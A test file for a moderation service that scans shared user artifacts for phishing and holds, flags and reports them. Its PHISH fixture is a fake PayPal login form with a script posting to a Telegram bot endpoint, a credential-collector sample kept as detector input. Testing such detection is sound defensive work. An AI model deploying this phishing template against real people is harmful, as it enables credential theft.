import { afterEach, describe, expect, it } from "vitest";
import { client, startFixture, type Fixture } from "../test-harness.ts";
import { createMemoryObjectStore } from "../../../dashboard/server/pages/object-store.ts";
import { createMemoryModerationStore } from "./store.ts";
import { MODERATION } from "./moderation.ts";
import type { ScanRunner } from "./runner.ts";
import { threadRunner, ScanTimeout } from "./runner.ts";

const DAY = 86_400_000, MINUTE = 60_000;
const SECRET = "i".repeat(40);
const PHISH = `<title>PayPal</title><h1>Log in to your PayPal account</h1><form><input type="email"><input type="password"></form><script>fetch("https://api.telegram.org/bot000:fake/sendMessage",{method:"POST",body:"x"})</script>`;
const NOTIFY = `<title>Google</title><h1>Sign in</h1><input type="email"><input type="password">`;
const CLEAN = "<!doctype html><h1>Hello</h1><p>A small page.</p>";

let f: Fixture;
afterEach(async () => { await f?.close(); });

const objects = createMemoryObjectStore();
async function setup(options: { env?: Record<string, string>; runner?: ScanRunner; store?: ReturnType<typeof createMemoryModerationStore>; probe?: () => Promise<{ ok: boolean; status: number | null }> } = {}) {
  const store = options.store ?? createMemoryModerationStore(() => (f.repo as unknown as { all(): never[] }).all());
  f = await startFixture({ env: options.env, objects, moderation: { store, ...(options.runner ? { runner: options.runner } : {}), ...(options.probe ? { probeUsercontent: options.probe } : {}) } });
  const person = client(f);
  await person.signIn("acct_owner", { email: "owner@qa.dusk.test", name: "Owner", createdAt: Date.now() - 2 * DAY });
  const admin = client(f);
  await admin.signIn("acct_admin", { email: "admin@qa.dusk.test", name: "Admin", createdAt: Date.now() - 2 * DAY });
  return { store, person, admin, moderation: f.app.moderation };
}
async function makeApp(person: ReturnType<typeof client>, content: string, kind: "app" | "doc" = "app") {
  const made = await person.call("POST", "/v1/artifacts", { body: kind === "app" ? { title: "Site", kind, format: "html", content } : { title: "Notes", kind, content } });
  expect(made.status).toBe(201);
  return made.body.artifact.id as string;
}
const share = (person: ReturnType<typeof client>, id: string, level = "link") => person.call("PUT", `/v1/artifacts/${id}/share`, { body: { level } });
const internal = (path: string, method = "GET", body?: unknown) => client(f).call(method, path, { headers: { authorization: `Bearer ${SECRET}` }, ...(body ? { body } : {}), origin: null, csrf: null });
const later = (ms: number) => { f.clock.now += ms; };

describe("the automatic check", () => {
  it("scans an artifact when it is shared by link, holds a high-confidence phishing page and tells the owner and the admins once", async () => {
    const { person, admin, moderation, store } = await setup();
    const id = await makeApp(person, PHISH);
    await moderation.tick();
    expect(store.jobs.size).toBe(0);
    expect((await share(person, id)).status).toBe(200);
    await new Promise(resolve => setImmediate(resolve));
    expect(store.jobs.get(id)?.pending).toBe(true);
    await moderation.tick();
    expect((await f.repo.getArtifact(id))!.state).toBe("under_review");
    expect(f.closed).toContain(id);
    expect((await client(f).call("GET", `/v1/artifacts/${id}`)).body.error).toBe("under_review");
    expect(f.mail.filter(item => item.to === "owner@qa.dusk.test").map(item => item.subject)).toEqual(["Your dusk bot artifact is hidden while it is reviewed"]);
    const audit = (f.repo as unknown as { audit: Array<{ action: string; detail?: Record<string, unknown> }> }).audit;
    expect(audit.find(row => row.action === "mod_flag")?.detail).toMatchObject({ severity: "high", action: "hold" });
    expect(audit.some(row => row.action === "mod_hold")).toBe(true);
    expect(f.mail.filter(item => item.to === "mod@qa.dusk.test")).toHaveLength(0);
    later(MODERATION.holdBatchMs + 1);
    await moderation.tick();
    const admins = f.mail.filter(item => item.to === "mod@qa.dusk.test");
    expect(admins).toHaveLength(1);
    expect(admins[0]!.subject).toBe("Artifacts held automatically: 1");
    expect(admins[0]!.text).toContain("phishing.credentials_to_collector");
    expect(admins[0]!.text).toMatch(/One step undoes the hold: POST .*\/v1\/admin\/moderation\/flags\/flag_[\w-]+\/clear, or on the VPS node apps\/artifacts\/scripts\/moderation\.ts clear flag_/);
    // the same content again is no new incident: nothing queued, nothing mailed
    await moderation.rescan(id);
    later(MINUTE);
    await moderation.tick();
    later(MINUTE);
    await moderation.tick();
    expect(f.mail.filter(item => item.to === "mod@qa.dusk.test")).toHaveLength(1);
    const flags = await admin.call("GET", "/v1/admin/moderation/flags");
    expect(flags.status).toBe(200);
    expect(flags.body.flags).toHaveLength(1);
    expect(flags.body.flags[0]).toMatchObject({ artifactId: id, severity: "high", action: "hold", held: true, state: "under_review" });
    expect(flags.body.flags[0].findings[0].excerpt.length).toBeLessThanOrEqual(160);
  });

  it("never scans private or invited artifacts", async () => {
    const { person, moderation, store } = await setup();
    const id = await makeApp(person, PHISH);
    await share(person, id, "invited");
    await person.call("POST", `/v1/artifacts/${id}/versions`, { body: { content: PHISH + " ", baseVersion: 1 } });
    await moderation.tick();
    expect(store.jobs.size).toBe(0);
    expect(store.flags.size).toBe(0);
  });

  it("scans each new version of a shared app, notifies without holding at medium, and batches flags into one mail", async () => {
    const { person, moderation, store } = await setup();
    const first = await makeApp(person, CLEAN), second = await makeApp(person, CLEAN);
    await share(person, first);
    await share(person, second);
    await moderation.tick();
    expect(store.flags.size).toBe(0);
    await person.call("POST", `/v1/artifacts/${first}/versions`, { body: { content: NOTIFY, baseVersion: 1 } });
    await person.call("POST", `/v1/artifacts/${second}/versions`, { body: { content: NOTIFY.replace("Sign in", "Sign in now"), baseVersion: 1 } });
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    expect([...store.flags.values()].map(flag => flag.action)).toEqual(["notify", "notify"]);
    expect((await f.repo.getArtifact(first))!.state).toBe("active");
    await moderation.tick();
    expect(f.mail.filter(item => item.to === "mod@qa.dusk.test")).toHaveLength(0);
    later(MODERATION.batchMs + 1);
    await moderation.tick();
    const mails = f.mail.filter(item => item.to === "mod@qa.dusk.test");
    expect(mails).toHaveLength(1);
    expect(mails[0]!.subject).toBe("Artifacts flagged: 2");
  });

  it("debounces a shared doc's live edits: one scan per window, and a sweep catches edits a hook missed", async () => {
    const { person, moderation, store } = await setup();
    const id = await makeApp(person, "# Notes\n\nhello", "doc");
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    const scannedAt = store.jobs.get(id)!.lastScannedAt!.getTime(), seq = store.jobs.get(id)!.seq;
    for (let i = 0; i < 20; i++) moderation.docStored(`doc:${id}`);
    await new Promise(resolve => setTimeout(resolve, 5));
    const job = store.jobs.get(id)!;
    expect(job.pending).toBe(true);
    expect(job).toMatchObject({ seq: seq + 1, reason: "doc" });
    expect(job.dueAt.getTime()).toBeGreaterThanOrEqual(scannedAt + MODERATION.docGapMs);
    await moderation.tick();
    expect(store.jobs.get(id)!.pending).toBe(true);
    later(MODERATION.docGapMs + 1);
    await moderation.tick();
    expect(store.jobs.get(id)!.pending).toBe(false);
    moderation.docStored(`doc:${id}`);
    moderation.docStored("room:abc");
    moderation.docStored("not a doc");
    expect(store.jobs.get(id)!.seq).toBe(seq + 1);
    later(MODERATION.sweepEveryMs + 1);
    await f.repo.updateArtifact(id, { updatedAt: new Date(f.clock.now) });
    await moderation.tick();
    expect(store.jobs.get(id)!.reason).toBe("sweep");
  });

  it("a cleared flag undoes its hold in one step and the same content is never flagged again; new content is", async () => {
    const { person, admin, moderation, store } = await setup();
    const id = await makeApp(person, PHISH);
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    const flag = [...store.flags.values()][0]!;
    expect((await person.call("POST", `/v1/admin/moderation/flags/${flag._id}/clear`, { body: {} })).status).toBe(403);
    const cleared = await admin.call("POST", `/v1/admin/moderation/flags/${flag._id}/clear`, { body: { note: "their own demo" } });
    expect(cleared.body).toEqual({ ok: true, released: true });
    expect((await f.repo.getArtifact(id))!.state).toBe("active");
    expect((await admin.call("POST", `/v1/admin/moderation/flags/${flag._id}/clear`, { body: {} })).status).toBe(409);
    await store.putScan({ ...(await store.getScan(id))!, hash: "forgotten" });
    await moderation.rescan(id);
    await moderation.tick();
    expect([...store.flags.values()].filter(row => row.status === "open")).toHaveLength(0);
    expect((await f.repo.getArtifact(id))!.state).toBe("active");
    await person.call("POST", `/v1/artifacts/${id}/versions`, { body: { content: PHISH.replace("PayPal account", "PayPal account today"), baseVersion: 1 } });
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    expect([...store.flags.values()].filter(row => row.status === "open")).toHaveLength(1);
    expect((await f.repo.getArtifact(id))!.state).toBe("under_review");
  });

  it("closes a flag as actioned once the artifact is taken down", async () => {
    const { person, admin, moderation, store } = await setup();
    const id = await makeApp(person, PHISH);
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    expect((await admin.call("POST", `/v1/admin/artifacts/${id}/takedown`, { body: { reason: "phishing" } })).status).toBe(200);
    expect((await admin.call("GET", "/v1/admin/moderation/flags")).body.flags).toEqual([]);
    expect([...store.flags.values()][0]!.status).toBe("actioned");
    expect((await admin.call("GET", "/v1/admin/moderation/flags?status=actioned")).body.flags).toHaveLength(1);
  });

  it("DUSK_ARTIFACTS_AUTO_HOLD=0 flags and mails without holding; DUSK_ARTIFACTS_MODERATION=0 queues nothing", async () => {
    const { person, moderation, store } = await setup({ env: { DUSK_ARTIFACTS_AUTO_HOLD: "0" } });
    const id = await makeApp(person, PHISH);
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    await moderation.tick();
    expect((await f.repo.getArtifact(id))!.state).toBe("active");
    expect([...store.flags.values()][0]).toMatchObject({ action: "hold", held: false, wouldHold: true });
    later(MODERATION.batchMs + 1);
    await moderation.tick();
    expect(f.mail.find(item => item.to === "mod@qa.dusk.test")?.text).toContain("auto-hold is off, not held");
    await f.close();
    const off = await setup({ env: { DUSK_ARTIFACTS_MODERATION: "0" } });
    const other = await makeApp(off.person, PHISH);
    await share(off.person, other);
    off.moderation.docStored(`doc:${other}`);
    await off.moderation.tick();
    expect(off.store.jobs.size).toBe(0);
    expect((await internal("/v1/internal/moderation/health")).body).toMatchObject({ scanning: false });
  });

  it("a scanner crash never blocks saving, sharing or viewing; the job retries with backoff and then shows as failed in health", async () => {
    const broken: ScanRunner = { run: async () => { throw new Error("scanner exploded"); }, close: async () => {} };
    const { person, moderation, store } = await setup({ runner: broken });
    const id = await makeApp(person, PHISH);
    expect((await share(person, id)).status).toBe(200);
    expect((await person.call("POST", `/v1/artifacts/${id}/versions`, { body: { content: CLEAN, baseVersion: 1 } })).status).toBe(201);
    await new Promise(resolve => setImmediate(resolve));
    for (let i = 0; i < MODERATION.maxAttempts; i++) {
      await moderation.tick();
      later(31 * MINUTE);
    }
    expect(store.jobs.get(id)).toMatchObject({ pending: false, dead: true, lastError: "scanner exploded" });
    expect((await client(f).call("GET", `/v1/artifacts/${id}`)).status).toBe(200);
    const health = await internal("/v1/internal/moderation/health");
    expect(health.body.ok).toBe(false);
    expect(health.body.problems.join(" ")).toContain("scans_failed: 1");
    await moderation.rescan(id);
    expect(store.jobs.get(id)).toMatchObject({ pending: true, dead: false });
  });

  it("a hook that throws never fails the request it rides on", async () => {
    const store = createMemoryModerationStore();
    store.enqueue = async () => { throw new Error("database gone"); };
    const { person } = await setup({ store });
    const id = await makeApp(person, PHISH);
    expect((await share(person, id)).status).toBe(200);
    expect((await person.call("POST", `/v1/artifacts/${id}/versions`, { body: { content: CLEAN, baseVersion: 1 } })).status).toBe(201);
  });

  it("the queue survives a restart: pending work and an abandoned lease are picked up by the next process", async () => {
    const { person, moderation, store } = await setup();
    const id = await makeApp(person, PHISH);
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    const claimed = await store.claim(new Date(f.clock.now), MODERATION.leaseMs);
    expect(claimed?._id).toBe(id);
    await moderation.tick();
    expect(store.flags.size).toBe(0);
    await f.close();
    f = await startFixture({ repo: f.repo, objects, moderation: { store } });
    f.clock.now += MODERATION.leaseMs + 1;
    await f.app.moderation.tick();
    expect(store.flags.size).toBe(1);
  });

  it("health: unauthenticated callers get nothing; a stuck queue, an unhandled high flag, failed mail and a down user-content host are unhealthy", async () => {
    let up = true;
    const { person, moderation, store } = await setup({ probe: async () => ({ ok: up, status: up ? 200 : 502 }) });
    expect((await client(f).call("GET", "/v1/internal/moderation/health")).status).toBe(401);
    expect((await client(f).call("GET", "/v1/internal/moderation/health", { headers: { authorization: "Bearer wrong" } })).status).toBe(401);
    expect((await client(f).call("GET", "/v1/admin/moderation/flags")).status).toBe(401);
    expect((await person.call("GET", "/v1/admin/moderation/flags")).status).toBe(403);
    const healthy = await internal("/v1/internal/moderation/health");
    expect(healthy.body).toMatchObject({ ok: true, problems: [], queue: { pending: 0 }, flags: { open: { high: 0, medium: 0, low: 0 } }, underReview: 0, scanning: true, autoHold: true });
    const id = await makeApp(person, PHISH);
    await share(person, id);
    await new Promise(resolve => setImmediate(resolve));
    later(MODERATION.health.stuckMs + MINUTE);
    const stuck = await internal("/v1/internal/moderation/health");
    expect(stuck.body.problems.join(" ")).toContain("scanner_stuck");
    await moderation.tick();
    const flagged = await internal("/v1/internal/moderation/health");
    expect(flagged.body).toMatchObject({ ok: true, flags: { open: { high: 1 } }, underReview: 1 });
    expect(flagged.body.lastScanAt).toBe(f.clock.now);
    later(MODERATION.health.highOpenMs + MINUTE);
    f.mail.push = () => { throw new Error("smtp refused"); };
    for (let i = 0; i < MODERATION.mailAttempts; i++) await moderation.tick();
    up = false;
    const bad = await internal("/v1/internal/moderation/health");
    expect(bad.body.ok).toBe(false);
    expect(bad.body.problems.map((line: string) => line.split(":")[0])).toEqual(["usercontent", "flag_unhandled", "mail_failed"]);
    expect(bad.body.mailFailures.total).toBe(MODERATION.mailAttempts);
    expect((await store.mailCounts()).failed).toBe(1);
  });

  it("the backfill queues every link or public artifact in pages, and the internal routes list and clear flags", async () => {
    const { person, moderation, store } = await setup();
    const ids = [await makeApp(person, PHISH), await makeApp(person, CLEAN), await makeApp(person, CLEAN)];
    await share(person, ids[0]!, "public");
    await share(person, ids[1]!, "link");
    await new Promise(resolve => setImmediate(resolve));
    store.jobs.clear();
    const first = await internal("/v1/internal/moderation/backfill", "POST", { limit: 1 });
    expect(first.body).toMatchObject({ queued: 1 });
    const second = await internal("/v1/internal/moderation/backfill", "POST", { after: first.body.next, limit: 10 });
    expect(second.body.queued).toBe(1);
    expect((await internal("/v1/internal/moderation/backfill", "POST", { after: second.body.next })).body).toEqual({ queued: 0, next: null });
    expect([...store.jobs.keys()].sort()).toEqual([ids[0], ids[1]].sort());
    await moderation.tick();
    const listed = await internal("/v1/internal/moderation/flags");
    expect(listed.body.flags).toHaveLength(1);
    expect((await internal(`/v1/internal/moderation/flags/${listed.body.flags[0].id}/clear`, "POST", {})).body).toEqual({ ok: true, released: true });
    expect((await client(f).call("POST", "/v1/internal/moderation/backfill", { body: {} })).status).toBe(401);
  });
});

describe("the scan thread", () => {
  it("scans in a worker, ends one that runs past its time, and the next scan works", async () => {
    const runner = threadRunner({ timeoutMs: 10_000 });
    try {
      const verdict = await runner.run({ kind: "app", format: "html", title: "x", text: PHISH }, null);
      expect(verdict.action).toBe("hold");
      const tight = threadRunner({ timeoutMs: 1 });
      await expect(tight.run({ kind: "app", format: "html", title: "x", text: "<p>a</p>".repeat(200_000) }, null)).rejects.toBeInstanceOf(ScanTimeout);
      await tight.close();
      expect((await runner.run({ kind: "doc", format: "pm", title: "x", text: "hello" }, null)).action).toBeNull();
    } finally { await runner.close(); }
  }, 30_000);
});

const mongoUri = process.env.DUSK_TEST_MONGODB_URI;
describe.runIf(!!mongoUri)("the automatic check on MongoDB", () => {
  it("queues on share, holds, mails once and clears through the real store and repo", async () => {
    const { MongoClient } = await import("mongodb");
    const { openMongoRepo } = await import("../db/mongo.ts");
    const { createMongoModerationStore } = await import("./store.ts");
    const mongo = await new MongoClient(mongoUri!).connect();
    try {
      const db = mongo.db(`${process.env.DUSK_TEST_MONGODB_DB || "dusk_artifacts_test"}_modflow`);
      await db.dropDatabase();
      const repo = await openMongoRepo({ uri: mongoUri!, db: db.databaseName, client: mongo });
      f = await startFixture({ repo, moderation: { store: await createMongoModerationStore(db) } });
      const person = client(f);
      await person.signIn("acct_owner", { email: "owner@qa.dusk.test", name: "Owner", createdAt: Date.now() - 2 * DAY });
      const id = await makeApp(person, PHISH);
      await share(person, id);
      await new Promise(resolve => setTimeout(resolve, 50));
      await f.app.moderation.tick();
      expect((await repo.getArtifact(id))!.state).toBe("under_review");
      later(MODERATION.holdBatchMs + 1);
      await f.app.moderation.tick();
      await f.app.moderation.tick();
      expect(f.mail.filter(item => item.to === "mod@qa.dusk.test")).toHaveLength(1);
      const listed = await internal("/v1/internal/moderation/flags");
      expect((await internal(`/v1/internal/moderation/flags/${listed.body.flags[0].id}/clear`, "POST", {})).body).toEqual({ ok: true, released: true });
      expect((await repo.getArtifact(id))!.state).toBe("active");
      const health = await internal("/v1/internal/moderation/health");
      expect(health.body).toMatchObject({ ok: true, queue: { pending: 0 }, flags: { open: { high: 0 } }, underReview: 0 });
    } finally { await f.close(); f = undefined as unknown as Fixture; await mongo.close(); }
  });
});
